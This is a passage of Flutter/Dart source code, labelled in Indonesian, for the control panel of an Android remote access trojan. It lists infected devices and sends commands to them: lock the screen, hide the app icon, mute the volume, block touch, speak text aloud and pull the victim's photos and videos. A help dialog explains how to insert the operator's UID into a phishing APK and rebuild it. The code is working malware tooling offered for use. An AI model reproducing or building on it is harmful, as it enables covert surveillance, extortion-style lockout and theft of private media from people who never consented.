                      Text(_started ? 'Menunggu frame...' : 'Memulai stream...', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54)),
                    ]),
            ),
          ),
        ],
      ),
    );
  }
}

class Base64Image extends StatelessWidget {
  const Base64Image({super.key, required this.data, this.fit = BoxFit.contain, this.borderRadius});
  final String data; final BoxFit fit; final BorderRadius? borderRadius;
  @override
  Widget build(BuildContext context) {
    try {
      var raw = data;
      if (raw.contains(',')) raw = raw.split(',').last;
      final bytes = base64Decode(raw);
      final image = Image.memory(bytes, fit: fit, gaplessPlayback: true);
      if (borderRadius != null) return ClipRRect(borderRadius: borderRadius!, child: image);
      return image;
    } catch (_) { return const Center(child: Icon(Icons.broken_image_outlined, color: Colors.white38)); }
  }
}

// ═════════════════════════════════════════════════════════════════════════
// UI LAYER (SESUAI HTML)
// ═════════════════════════════════════════════════════════════════════════

void showHtmlToast(BuildContext context, String msg) {
  final overlay = Overlay.of(context);
  late OverlayEntry entry;
  entry = OverlayEntry(builder: (ctx) => _HtmlToast(message: msg, onDismiss: () => entry.remove()));
  overlay.insert(entry);
}

class _HtmlToast extends StatefulWidget {
  const _HtmlToast({required this.message, required this.onDismiss});
  final String message; final VoidCallback onDismiss;
  @override State<_HtmlToast> createState() => _HtmlToastState();
}

class _HtmlToastState extends State<_HtmlToast> with SingleTickerProviderStateMixin {
  late final AnimationController _ctrl;
  Timer? _timer;

  @override
  void initState() {
    super.initState();
    _ctrl = AnimationController(vsync: this, duration: const Duration(milliseconds: 300))..forward();
    _timer = Timer(const Duration(seconds: 2), () async {
      await _ctrl.reverse();
      widget.onDismiss();
    });
  }

  @override
  void dispose() { _timer?.cancel(); _ctrl.dispose(); super.dispose(); }

  @override
  Widget build(BuildContext context) {
    return Positioned(
      bottom: 90, left: 0, right: 0,
      child: SafeArea(
        child: Center(
          child: FadeTransition(
            opacity: _ctrl,
            child: SlideTransition(
              position: Tween<Offset>(begin: const Offset(0, 0.5), end: Offset.zero).animate(_ctrl),
              child: Material(
                color: Colors.transparent,
                child: Container(
                  padding: const EdgeInsets.symmetric(horizontal: 20, vertical: 12),
                  decoration: BoxDecoration(color: Colors.white, borderRadius: BorderRadius.circular(8), boxShadow: const [BoxShadow(color: Colors.black54, blurRadius: 15, offset: Offset(0, 5))]),
                  child: Text(widget.message, style: TextStyle(fontFamily: 'Orbitron', color: Colors.black, fontSize: 12, fontWeight: FontWeight.w600)),
                ),
              ),
            ),
          ),
        ),
      ),
    );
  }
}

class HoxtenRatPage extends StatelessWidget {
  final VoidCallback? onBack;
  const HoxtenRatPage({super.key, this.onBack});

  @override
  Widget build(BuildContext context) {
    return MultiProvider(
      providers: [
        ChangeNotifierProvider(create: (_) => HoxtenAuthService()),
        ChangeNotifierProvider(create: (_) => HoxtenSocketService()),
      ],
      child: _HoxtenRatPageView(onBack: onBack),
    );
  }
}

class _HoxtenRatPageView extends StatefulWidget {
  final VoidCallback? onBack;
  const _HoxtenRatPageView({this.onBack});
  @override State<_HoxtenRatPageView> createState() => _HoxtenRatPageViewState();
}

class _HoxtenRatPageViewState extends State<_HoxtenRatPageView> {
  int _currentView = 0; // 0: devices, 1: control, 2: messages
  String? _bootError;
  bool _booting = true;

  @override
  void initState() {
    super.initState();
    WidgetsBinding.instance.addPostFrameCallback((_) => _bootstrap());
  }

  Future<void> _bootstrap() async {
    final auth = context.read<HoxtenAuthService>();
    final socket = context.read<HoxtenSocketService>();
    try {
      final token = await auth.ensureSession(forceRefresh: socket.lastError != null);
      socket.connect(token);
      if (mounted) setState(() { _bootError = null; _booting = false; });
    } catch (e) {
      if (mounted) setState(() { _bootError = e.toString(); _booting = false; });
    }
  }

  void _switchView(int index) {
    if (index == 1 && context.read<HoxtenSocketService>().selectedDeviceId == null) {
      showHtmlToast(context, 'Pilih device terlebih dahulu!');
      return;
    }
    if (index == 2 && context.read<HoxtenSocketService>().selectedDeviceId == null) {
      showHtmlToast(context, 'Pilih device terlebih dahulu!');
      return;
    }
    setState(() => _currentView = index);
  }

  // Method Baru: Untuk menampilkan dialog tutorial UID
  void _showUidTutorial(HoxtenSocketService socket) {
    showDialog(
      context: context,
      builder: (ctx) => AlertDialog(
        backgroundColor: const Color(0xFF111111),
        shape: RoundedRectangleBorder(
          borderRadius: BorderRadius.circular(16),
          side: const BorderSide(color: Color(0xFF333333)),
        ),
        title: Row(
          children: [
            const Icon(Icons.school_outlined, size: 18, color: Color(0xFFe63946)),
            const SizedBox(width: 8),
            Text('Tutorial UID', style: const TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 15, fontWeight: FontWeight.w700)),
          ],
        ),
        content: Column(
          mainAxisSize: MainAxisSize.min,
          crossAxisAlignment: CrossAxisAlignment.start,
          children: [
            Text('Cara ganti UID di Apk Phising:', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white70, fontSize: 12)),
            const SizedBox(height: 10),
            Text('1. Buka project Apk Phising', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54, fontSize: 11)),
            const SizedBox(height: 6),
            Text('2. Masuk ke file:', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54, fontSize: 11)),
            Container(
              width: double.infinity,
              padding: const EdgeInsets.all(8),
              margin: const EdgeInsets.only(top: 4, bottom: 8),
              decoration: BoxDecoration(
                color: const Color(0xFF0a0a0f),
                borderRadius: BorderRadius.circular(6),
                border: Border.all(color: const Color(0xFF333333)),
              ),
              child: Text('android/app/src/main/assets/uid.json', style: TextStyle(fontFamily: 'monospace', color: Colors.white70, fontSize: 10)),
            ),
            Text('3. Ganti UID dengan punya kamu (tap untuk salin):', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54, fontSize: 11)),
            const SizedBox(height: 8),
            InkWell(
              onTap: () {
                Clipboard.setData(ClipboardData(text: socket.myUid ?? ''));
                ScaffoldMessenger.of(context).showSnackBar(
                  const SnackBar(content: Text('UID disalin!')),
                );
              },
              borderRadius: BorderRadius.circular(8),
              child: Container(
                width: double.infinity,
                padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 12),
                decoration: BoxDecoration(
                  color: const Color(0xFF0a0a0f),
                  borderRadius: BorderRadius.circular(8),
                  border: Border.all(color: const Color(0xFFe63946)),
                ),
                child: Row(
                  mainAxisSize: MainAxisSize.min,
                  children: [
                    Expanded(
                      child: Text(
                        socket.myUid ?? 'Memuat UID...',
                        style: TextStyle(fontFamily: 'monospace', color: Colors.white, fontSize: 11),
                      ),
                    ),
                    const SizedBox(width: 8),
                    const Icon(Icons.copy, size: 14, color: Color(0xFFe63946)),
                  ],
                ),
              ),
            ),
            const SizedBox(height: 10),
            Text('4. Build ulang APK', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54, fontSize: 11)),
          ],
        ),
        actions: [
          TextButton(
            onPressed: () => Navigator.pop(ctx),
            child: Text('Tutup', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54)),
          ),
        ],
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: Colors.black,
      body: _booting
        ? const Center(child: CircularProgressIndicator(color: Color(0xFFe63946)))
        : _bootError != null
          ? _buildError()
          : SafeArea(
              child: Column(
                children: [
                  _buildAppBar(),
                  Expanded(
                    child: AnimatedSwitcher(
                      duration: const Duration(milliseconds: 350),
                      transitionBuilder: (child, animation) {
                        return FadeTransition(
                          opacity: animation,
                          child: SlideTransition(
                            position: Tween<Offset>(begin: const Offset(0, 0.05), end: Offset.zero).animate(animation),
                            child: child,
                          ),
                        );
                      },
                      child: _buildView(),
                    ),
                  ),
                ],
              ),
            ),
    );
  }

  Widget _buildAppBar() {
    final socket = context.read<HoxtenSocketService>();
    return Container(
      height: 56,
      padding: const EdgeInsets.symmetric(horizontal: 16),
      decoration: BoxDecoration(
        color: Colors.black.withOpacity(0.88),
        border: const Border(bottom: BorderSide(color: Color(0x38E63946), width: 1)),
      ),
      child: Row(
        mainAxisAlignment: MainAxisAlignment.spaceBetween,
        children: [
          Row(
            children: [
              Container(
                width: 180, height: 40,
                decoration: BoxDecoration(
                  border: Border.all(color: const Color(0x38E63946)),
                  borderRadius: BorderRadius.circular(10),
                  color: const Color(0x0DE63946),
                ),
                clipBehavior: Clip.antiAlias,
                child: Image.asset('assets/videos/header.gif', fit: BoxFit.cover),
              ),
              const SizedBox(width: 12),
              Text('Remote Access Trojan', style: TextStyle(fontFamily: 'Orbitron', fontSize: 11, fontWeight: FontWeight.w700, color: Colors.white)),
            ],
          ),
          Row(
            children: [
              // 👇 TOMBOL HELP BARU DI SINI
              IconButton(
                icon: const Icon(Icons.help_outline, color: Colors.white54),
                onPressed: () => _showUidTutorial(socket),
                tooltip: 'Tutorial UID',
              ),
              IconButton(
                icon: const Icon(Icons.refresh, color: Color(0xFFe63946)),
                onPressed: _bootstrap,
              ),
            ],
          ),
        ],
      ),
    );
  }

  Widget _buildView() {
    switch (_currentView) {
      case 0: return _ViewDevices(key: const ValueKey(0), onOpenControl: () => _switchView(1), onOpenMessages: () => _switchView(2));
      case 1: return _ViewControl(key: const ValueKey(1), onOpenDevices: () => _switchView(0), onOpenMessages: () => _switchView(2));
      case 2: return _ViewMessages(key: const ValueKey(2), onOpenDevices: () => _switchView(0), onOpenControl: () => _switchView(1));
      default: return const SizedBox();
    }
  }

  Widget _buildError() {
    return Center(
      child: Padding(
        padding: const EdgeInsets.all(24),
        child: Container(
          padding: const EdgeInsets.all(24),
          decoration: BoxDecoration(color: const Color(0xFF141414), borderRadius: BorderRadius.circular(16), border: Border.all(color: const Color(0xFF333333))),
          child: Column(
            mainAxisSize: MainAxisSize.min,
            children: [
              const Icon(Icons.wifi_off_rounded, size: 40, color: Color(0xFFe63946)),
              const SizedBox(height: 12),
              Text('Core gagal connect', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 16, fontWeight: FontWeight.w700)),
              const SizedBox(height: 8),
              Text(_bootError ?? '', textAlign: TextAlign.center, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white70, fontSize: 13)),
              const SizedBox(height: 16),
              FilledButton(
                style: FilledButton.styleFrom(backgroundColor: const Color(0xFFe63946), foregroundColor: Colors.white),
                onPressed: () { setState(() { _booting = true; _bootError = null; }); _bootstrap(); },
                child: const Text('COBA LAGI'),
              ),
            ],
          ),
        ),
      ),
    );
  }
}

// ═════════════════════════════════════════════════════════════════════════
// VIEW DEVICES
// ═════════════════════════════════════════════════════════════════════════

class _ViewDevices extends StatefulWidget {
  final VoidCallback onOpenControl;
  final VoidCallback onOpenMessages;
  const _ViewDevices({super.key, required this.onOpenControl, required this.onOpenMessages});

  @override State<_ViewDevices> createState() => _ViewDevicesState();
}

class _ViewDevicesState extends State<_ViewDevices> {
  bool _showAll = false;

  @override
  Widget build(BuildContext context) {
    final socket = context.watch<HoxtenSocketService>();
    final activeDevices = socket.devices.length;
    final offlineDevices = 0; // Dummy logic

    return SingleChildScrollView(
      padding: const EdgeInsets.fromLTRB(16, 0, 16, 40),
      child: Column(
        crossAxisAlignment: CrossAxisAlignment.start,
        children: [
          // Wide Banner
          Container(
            height: 170, width: double.infinity,
            margin: const EdgeInsets.only(bottom: 20),
            decoration: BoxDecoration(borderRadius: BorderRadius.circular(18), image: const DecorationImage(image: NetworkImage('https://files.catbox.moe/fzjlnx.png'), fit: BoxFit.cover,)),
          ),
          // Greeting
          Text('Selamat Datang Kembali', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54, fontSize: 11, letterSpacing: 1.5)),
          const SizedBox(height: 4),
          Text('INDICTIVE CORE', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 20, fontWeight: FontWeight.w700)),
          const SizedBox(height: 20),
          // Stats Grid
          Row(
            children: [
              Expanded(child: _StatBox(icon: Icons.phone_android, color: const Color(0xFFe63946), value: activeDevices.toString(), label: 'Active Devices')),
              const SizedBox(width: 14),
              Expanded(child: _StatBox(icon: Icons.error_outline, color: const Color(0xFF9b1c1c), value: offlineDevices.toString(), label: 'Device Offline')),
            ],
          ),
          const SizedBox(height: 24),
          // Device Header
          Row(
            mainAxisAlignment: MainAxisAlignment.spaceBetween,
            children: [
              _SectionTitle(title: 'DEVICES'),
              TextButton(
                style: TextButton.styleFrom(backgroundColor: const Color(0x24E63946), shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(8), side: const BorderSide(color: Color(0x38E63946)))),
                onPressed: () => setState(() => _showAll = !_showAll),
                child: Row(children: [
                  Text(_showAll ? 'BACK' : 'VIEW ALL', style: TextStyle(fontFamily: 'Orbitron', color: const Color(0xFFe63946), fontSize: 10, fontWeight: FontWeight.w600, letterSpacing: 1)),
                  const SizedBox(width: 6),
                  Icon(_showAll ? Icons.arrow_back : Icons.arrow_forward, color: const Color(0xFFe63946), size: 12),
                ]),
              ),
            ],
          ),
          const SizedBox(height: 14),
          // Device List
          if (socket.devices.isEmpty)
            Padding(padding: const EdgeInsets.all(40), child: Center(child: Text('NO DEVICES AVAILABLE', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54, fontSize: 11))))
          else if (_showAll)
            Column(children: socket.devices.map((d) => _DeviceCard(device: d, selected: socket.selectedDeviceId == d.id, onTap: () => socket.selectDevice(d.id))).toList())
          else
            SizedBox(
              height: 150,
              child: ListView.separated(
                scrollDirection: Axis.horizontal,
                itemCount: socket.devices.length,
                separatorBuilder: (_, __) => const SizedBox(width: 12),
                itemBuilder: (_, i) => _DeviceCard(device: socket.devices[i], selected: socket.selectedDeviceId == socket.devices[i].id, onTap: () => socket.selectDevice(socket.devices[i].id)),
              ),
            ),
          const SizedBox(height: 24),
          // Control Launch
          if (socket.selectedDevice != null) ...[
            Container(
              decoration: BoxDecoration(border: Border.all(color: const Color(0x38E63946)), borderRadius: BorderRadius.circular(18), gradient: const LinearGradient(colors: [Color(0xFF181818), Color(0xFF080808)], begin: Alignment.topCenter, end: Alignment.bottomCenter)),
              child: Column(
                children: [
                  Container(
                    padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 14),
                    decoration: const BoxDecoration(border: Border(bottom: BorderSide(color: Color(0xFF222222))), color: Color(0x08E63946)),
                    child: Row(
                      mainAxisAlignment: MainAxisAlignment.spaceBetween,
                      children: [
                        Row(children: [_PulseDot(), const SizedBox(width: 8), Text('DEVICE TERPILIH', style: TextStyle(fontFamily: 'Orbitron', color: const Color(0xFFe63946), fontSize: 11, fontWeight: FontWeight.w700, letterSpacing: 1.5))]),
                        const Icon(Icons.shield, color: Color(0xFFe63946), size: 16),
                      ],
                    ),
                  ),
                  Padding(
                    padding: const EdgeInsets.all(16),
                    child: Row(
                      crossAxisAlignment: CrossAxisAlignment.start,
                      children: [
                        Container(width: 50, height: 50, decoration: BoxDecoration(borderRadius: BorderRadius.circular(14), color: const Color(0x24E63946), border: Border.all(color: const Color(0x38E63946))), child: const Icon(Icons.phone_android, color: Color(0xFFe63946))),
                        const SizedBox(width: 16),
                        Expanded(
                          child: Column(
                            crossAxisAlignment: CrossAxisAlignment.start,
                            children: [
                              Text(socket.selectedDevice!.name, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 16, fontWeight: FontWeight.w700), maxLines: 1, overflow: TextOverflow.ellipsis),
                              const SizedBox(height: 12),
                              _InfoRow(icon: Icons.fingerprint, text: socket.selectedDevice!.id),
                              const SizedBox(height: 8),
                              _InfoRow(icon: Icons.code, text: 'Android ${socket.selectedDevice!.androidVersion} · SDK ${socket.selectedDevice!.sdkVersion}'),
                              const SizedBox(height: 8),
                              _InfoRow(icon: Icons.battery_charging_full, text: 'Baterai: ${socket.selectedDevice!.battery}%'),
                            ],
                          ),
                        ),
                      ],
                    ),
                  ),
                  Padding(
                    padding: const EdgeInsets.fromLTRB(16, 0, 16, 18),
                    child: Row(
                      children: [
                        Expanded(child: _ActionButton(label: 'PESAN', icon: Icons.message, onTap: widget.onOpenMessages)),
                        const SizedBox(width: 10),
                        Expanded(child: _ActionButton(label: 'BUKA CONTROL', icon: Icons.arrow_forward, isPrimary: true, onTap: widget.onOpenControl)),
                      ],
                    ),
                  ),
                ],
              ),
            ),
          ],
        ],
      ),
    );
  }
}

class _StatBox extends StatelessWidget {
  final IconData icon; final Color color; final String value; final String label;
  const _StatBox({required this.icon, required this.color, required this.value, required this.label});

  @override
  Widget build(BuildContext context) {
    return Container(
      padding: const EdgeInsets.all(14),
      decoration: BoxDecoration(borderRadius: BorderRadius.circular(16), gradient: const LinearGradient(colors: [Color(0x0DFFFFFF), Color(0x66000000)]), border: Border.all(color: const Color(0x14FFFFFF))),
      child: Row(
        children: [
          Icon(icon, color: color, size: 22),
          const SizedBox(width: 12),
          Column(
            crossAxisAlignment: CrossAxisAlignment.start,
            children: [
              Text(value, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 18, fontWeight: FontWeight.w700)),
              const SizedBox(height: 2),
              Text(label, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54, fontSize: 10, letterSpacing: 0.5)),
            ],
          ),
        ],
      ),
    );
  }
}

class _SectionTitle extends StatelessWidget {
  final String title;
  const _SectionTitle({required this.title});

  @override
  Widget build(BuildContext context) {
    return Row(
      children: [
        Text(title, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 16, fontWeight: FontWeight.bold)),
        const SizedBox(width: 10),
        Container(height: 1, width: 60, decoration: const BoxDecoration(gradient: LinearGradient(colors: [Color(0x38E63946), Colors.transparent]))),
      ],
    );
  }
}

class _InfoRow extends StatelessWidget {
  final IconData icon; final String text;
  const _InfoRow({required this.icon, required this.text});

  @override
  Widget build(BuildContext context) {
    return Row(
      children: [
        Icon(icon, color: Colors.white54, size: 16),
        const SizedBox(width: 8),
        Expanded(child: Text(text, style: TextStyle(fontFamily: 'Orbitron', color: const Color(0xB3FFFFFF), fontSize: 12), maxLines: 1, overflow: TextOverflow.ellipsis)),
      ],
    );
  }
}

class _ActionButton extends StatelessWidget {
  final String label; final IconData icon; final bool isPrimary; final VoidCallback onTap;
  const _ActionButton({required this.label, required this.icon, this.isPrimary = false, required this.onTap});

  @override
  Widget build(BuildContext context) {
    return Material(
      color: Colors.transparent,
      child: InkWell(
        onTap: onTap,
        borderRadius: BorderRadius.circular(12),
        child: Ink(
          height: 48,
          decoration: BoxDecoration(
            color: isPrimary ? const Color(0xFFe63946) : const Color(0xFF111111),
            border: Border.all(color: isPrimary ? Colors.transparent : const Color(0xFF333333)),
            borderRadius: BorderRadius.circular(12),
          ),
          child: Row(
            mainAxisAlignment: MainAxisAlignment.center,
            children: [
              if (!isPrimary) ...[Icon(icon, color: const Color(0xB3FFFFFF), size: 16), const SizedBox(width: 8)],
              Text(label, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 11, fontWeight: FontWeight.w700, letterSpacing: 1)),
              if (isPrimary) ...[const SizedBox(width: 8), Icon(icon, color: Colors.white, size: 16)],
            ],
          ),
        ),
      ),
    );
  }
}

class _PulseDot extends StatefulWidget {
  const _PulseDot();
  @override State<_PulseDot> createState() => _PulseDotState();
}

class _PulseDotState extends State<_PulseDot> with SingleTickerProviderStateMixin {
  late AnimationController _ctrl;
  @override
  void initState() {
    super.initState();
    _ctrl = AnimationController(vsync: this, duration: const Duration(seconds: 2))..repeat(reverse: true);
  }
  @override
  void dispose() { _ctrl.dispose(); super.dispose(); }

  @override
  Widget build(BuildContext context) {
    return AnimatedBuilder(
      animation: _ctrl,
      builder: (_, __) {
        return Container(
          width: 8, height: 8,
          decoration: BoxDecoration(
            color: const Color(0xFFe63946),
            shape: BoxShape.circle,
            boxShadow: [BoxShadow(color: const Color(0xFFe63946).withOpacity(0.5 + _ctrl.value * 0.5), blurRadius: 8)],
          ),
        );
      },
    );
  }
}

class _DeviceCard extends StatelessWidget {
  final HoxtenDeviceModel device; final bool selected; final VoidCallback onTap;
  const _DeviceCard({required this.device, required this.selected, required this.onTap});

  @override
  Widget build(BuildContext context) {
    return Container(
      width: 260, margin: const EdgeInsets.only(bottom: 12),
      child: Material(
        color: Colors.transparent,
        child: InkWell(
          onTap: onTap,
          borderRadius: BorderRadius.circular(16),
          child: Ink(
            decoration: BoxDecoration(
              gradient: LinearGradient(colors: selected ? [const Color(0xFF2e1a1d), const Color(0xFF0b0b0b)] : [const Color(0xFF1a1a1a), const Color(0xFF090909)]),
              border: Border.all(color: selected ? const Color(0xFFe63946) : const Color(0xFF292929)),
              borderRadius: BorderRadius.circular(16),
              boxShadow: selected ? [BoxShadow(color: const Color(0xFFe63946).withOpacity(0.15), blurRadius: 15)] : [],
            ),
            child: Padding(
              padding: const EdgeInsets.all(14),
              child: Row(
                children: [
                  // Phone Mockup
                  SizedBox(
                    width: 40,
                    child: Column(
                      children: [
                        Container(
                          width: 28, height: 42,
                          decoration: BoxDecoration(border: Border.all(color: Colors.grey, width: 2), borderRadius: BorderRadius.circular(4), color: const Color(0xFF050505)),
                          child: Padding(padding: const EdgeInsets.only(top: 5, bottom: 10, left: 2, right: 2), child: Container(decoration: BoxDecoration(color: selected ? Colors.white.withOpacity(0.25) : Colors.white.withOpacity(0.12), border: Border.all(color: Colors.grey), borderRadius: BorderRadius.circular(2)))),
                        ),
                        const SizedBox(height: 6),
                        Container(
                          width: 28, height: 6,
                          decoration: BoxDecoration(border: Border.all(color: Colors.grey), borderRadius: BorderRadius.circular(2)),
                          padding: const EdgeInsets.all(1),
                          child: Align(alignment: Alignment.centerLeft, child: FractionallySizedBox(widthFactor: (device.battery / 100).clamp(0.1, 1.0), child: Container(decoration: BoxDecoration(color: device.battery <= 20 ? const Color(0xFFffc34d) : const Color(0xFFe63946), borderRadius: BorderRadius.circular(1))))),
                        ),
                        const SizedBox(height: 2),
                        Text('${device.battery}%', style: TextStyle(fontFamily: 'Orbitron', color: const Color(0xB3FFFFFF), fontSize: 10, fontWeight: FontWeight.w600)),
                      ],
                    ),
                  ),
                  const SizedBox(width: 12),
                  // Info
                  Expanded(
                    child: Column(
                      crossAxisAlignment: CrossAxisAlignment.start,
                      children: [
                        Text(device.name, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 14, fontWeight: FontWeight.w700), maxLines: 1, overflow: TextOverflow.ellipsis),
                        const SizedBox(height: 4),
                        Text(device.id, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54, fontSize: 10), maxLines: 1, overflow: TextOverflow.ellipsis),
                        const SizedBox(height: 4),
                        Text('Android ${device.androidVersion} · SDK ${device.sdkVersion}', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54, fontSize: 10), maxLines: 1, overflow: TextOverflow.ellipsis),
                      ],
                    ),
                  ),
                  // Right
                  Column(
                    children: [
                      const _PulseDot(),
                      const SizedBox(height: 6),
                      if (selected) Container(width: 20, height: 20, decoration: BoxDecoration(color: const Color(0xFFe63946), borderRadius: BorderRadius.circular(6)), child: const Icon(Icons.check, color: Colors.white, size: 11)) else const SizedBox(width: 20, height: 20),
                    ],
                  ),
                ],
              ),
            ),
          ),
        ),
      ),
    );
  }
}

// ═════════════════════════════════════════════════════════════════════════
// VIEW CONTROL
// ═════════════════════════════════════════════════════════════════════════

class _ViewControl extends StatefulWidget {
  final VoidCallback onOpenDevices; final VoidCallback onOpenMessages;
  const _ViewControl({super.key, required this.onOpenDevices, required this.onOpenMessages});
  @override State<_ViewControl> createState() => _ViewControlState();
}

class _ViewControlState extends State<_ViewControl> {
  final _cmd = HoxtenCommandService();
  bool _busy = false;

  Future<void> _run(String command, [dynamic value]) async {
    final socket = context.read<HoxtenSocketService>();
    final token = socket.commandToken; final id = socket.selectedDeviceId;
    if (id == null) return;
    setState(() => _busy = true);
    try {
      if (token == null) { if (mounted) showHtmlToast(context, 'Menunggu sesi RAT — tap refresh'); return; }
      await _cmd.send(token: token, deviceId: id, command: command, value: value);
    } catch (e) { if (mounted) showHtmlToast(context, e.toString()); }
    finally { if (mounted) setState(() => _busy = false); }
  }

  @override
  Widget build(BuildContext context) {
    final socket = context.watch<HoxtenSocketService>();
    final device = socket.selectedDevice;
    if (device == null) return Center(child: Text('No device selected', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54)));

    final s = device.status;

    return Stack(
      children: [
        ListView(
          padding: const EdgeInsets.fromLTRB(16, 16, 16, 40),
          children: [
            _SectionTitle(title: 'CONTROL CENTER'),
            const SizedBox(height: 14),
            Row(
              children: [
                Expanded(child: _ActionButton(label: 'PILIH DEVICE', icon: Icons.arrow_back, onTap: widget.onOpenDevices)),
                const SizedBox(width: 10),
                Expanded(child: _ActionButton(label: 'PESAN', icon: Icons.arrow_forward, onTap: widget.onOpenMessages)),
              ],
            ),
            const SizedBox(height: 20),
            // Ctrl Banner
            Container(
              padding: const EdgeInsets.all(20),
              decoration: BoxDecoration(borderRadius: BorderRadius.circular(20), gradient: const LinearGradient(colors: [Color(0xFF141414), Color(0xFF0a0a0a)]), border: Border.all(color: const Color(0xFF2a2a2a))),
              child: Stack(
                children: [
                  Positioned(top: -50, right: -20, child: Container(width: 200, height: 200, decoration: BoxDecoration(shape: BoxShape.circle, gradient: RadialGradient(colors: [const Color(0x1FE63946), Colors.transparent])))),
                  Column(
                    crossAxisAlignment: CrossAxisAlignment.start,
                    children: [
                      Row(
                        children: [
                          Container(width: 54, height: 54, decoration: BoxDecoration(borderRadius: BorderRadius.circular(14), color: const Color(0x24E63946), border: Border.all(color: const Color(0x38E63946))), child: const Icon(Icons.phone_android, color: Color(0xFFe63946))),
                          const SizedBox(width: 16),
                          Expanded(
                            child: Column(
                              crossAxisAlignment: CrossAxisAlignment.start,
                              children: [
                                Row(children: [const _PulseDot(), const SizedBox(width: 6), Text('ONLINE', style: TextStyle(fontFamily: 'Orbitron', color: const Color(0xFFe63946), fontSize: 10, fontWeight: FontWeight.w700))]),
                                const SizedBox(height: 4),
                                Text(device.name, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 17, fontWeight: FontWeight.w700), maxLines: 1, overflow: TextOverflow.ellipsis),
                                Text('Android ${device.androidVersion} · SDK ${device.sdkVersion}', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54, fontSize: 12)),
                              ],
                            ),
                          ),
                        ],
                      ),
                      const SizedBox(height: 20),
                      Container(
                        padding: const EdgeInsets.symmetric(vertical: 14),
                        decoration: BoxDecoration(color: Colors.black.withOpacity(0.3), borderRadius: BorderRadius.circular(14), border: Border.all(color: const Color(0xFF1f1f1f))),
                        child: Row(
                          children: [
                            Expanded(child: _CtrlStatItem(icon: Icons.battery_charging_full, color: const Color(0xFF4dabff), value: '${device.battery}%', label: 'Baterai')),
                            Container(width: 1, height: 30, color: const Color(0xFF1f1f1f)),
                            Expanded(child: _CtrlStatItem(icon: Icons.thermostat, color: const Color(0xFFffc34d), value: '34°C', label: 'Suhu')),
                            Container(width: 1, height: 30, color: const Color(0xFF1f1f1f)),
                            Expanded(child: _CtrlStatItem(icon: Icons.wifi, color: const Color(0xFFa78bfa), value: 'WiFi', label: 'Jaringan')),
                          ],
                        ),
                      ),
                    ],
                  ),
                ],
              ),
            ),
            const SizedBox(height: 24),
            _SectionTitle(title: 'KONTROL CEPAT'),
            const SizedBox(height: 14),
            GridView.count(
              shrinkWrap: true, physics: const NeverScrollableScrollPhysics(),
              crossAxisCount: 2, mainAxisSpacing: 14, crossAxisSpacing: 14, childAspectRatio: 1.5,
              children: [
                _QuickTile(icon: Icons.flash_on, color: const Color(0xFFffc34d), title: 'Flashlight', subtitle: s.flashlight ? 'Aktif' : 'Off', active: s.flashlight, onTap: () => _run('flashlight', !s.flashlight)),
                _QuickTile(icon: Icons.lock, color: const Color(0xFF9b1c1c), title: 'Lock Device', subtitle: s.deviceLocked ? 'Locked' : 'Off', active: s.deviceLocked, onTap: () async {
                  if (!s.deviceLocked) {
                    final title = await showPromptDialog(context, title: 'Lock Device', hint: 'Judul lock screen', initial: 'Locked');
                    if (title != null) await _run('lockDevice', jsonEncode({'title': title}));
                  } else { await _run('unlockDevice'); }
                }),
                _QuickTile(icon: Icons.visibility_off, color: const Color(0xFFff8a3d), title: 'Hide Icon', subtitle: s.iconHidden ? 'Hidden' : 'Off', active: s.iconHidden, onTap: () => _run('hideIcon', !s.iconHidden ? 'true' : 'false')),
                _QuickTile(icon: Icons.volume_off, color: const Color(0xFFe63946), title: 'Mute Volume', subtitle: s.volumeMuted ? 'Muted' : 'Off', active: s.volumeMuted, onTap: () => _run('muteVolume', !s.volumeMuted ? 'true' : 'false')),
              ],
            ),
            const SizedBox(height: 24),
            _SectionTitle(title: 'AKSI LANJUTAN'),
            const SizedBox(height: 14),
            Container(
              decoration: BoxDecoration(borderRadius: BorderRadius.circular(16), gradient: const LinearGradient(colors: [Color(0xFF121212), Color(0xFF080808)]), border: Border.all(color: const Color(0xFF1f1f1f))),
              child: Column(
                children: [
                  _AdvRow(icon: Icons.touch_app, color: const Color(0xFFa78bfa), title: 'Stuck Layar', subtitle: 'Kunci sentuhan layar target', onTap: () async {
                    final msg = await showPromptDialog(context, title: 'Block Touch', hint: 'Pesan overlay', initial: 'Layar diblokir');
                    if (msg != null) await _run('touchBlock', jsonEncode({'message': msg, 'duration': 0}));
                  }),
                  _AdvRow(icon: Icons.record_voice_over, color: const Color(0xFFa78bfa), title: 'Text To Speech', subtitle: 'Ubah teks menjadi suara', onTap: () async {
                    final text = await showPromptDialog(context, title: 'Text to Speech', hint: 'Ketik teks', maxLines: 3);
                    if (text != null) await _run('ttsSpeak', {'text': text, 'lang': 'id'});
                  }),
                  _AdvRow(icon: Icons.image, color: const Color(0xFFe63946), title: 'Galeri', subtitle: 'Lihat foto & video target', onTap: () async {
                    await _run('getGallery');
                    showHtmlToast(context, 'Mengambil galeri...');
                  }),
